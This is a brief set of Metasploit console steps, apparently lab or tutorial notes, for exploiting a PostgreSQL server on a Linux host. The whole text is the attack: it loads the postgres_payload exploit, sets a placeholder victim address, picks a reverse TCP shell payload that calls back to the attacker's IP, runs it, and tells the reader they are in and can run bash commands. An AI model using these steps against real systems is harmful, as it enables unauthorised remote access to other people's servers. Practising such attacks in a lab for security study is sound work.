

search postgresl
use exploit/linux/postgres/postgres_payload
info
options
set RHOST LINUX_VICTIM_IP
show payloads
set payload generic/shell_reverse_tcp
options
set LHOST YOUR_IP_ADDRESS

run
your in! try some bash commands ie pwd / ls

ctrl z to background the session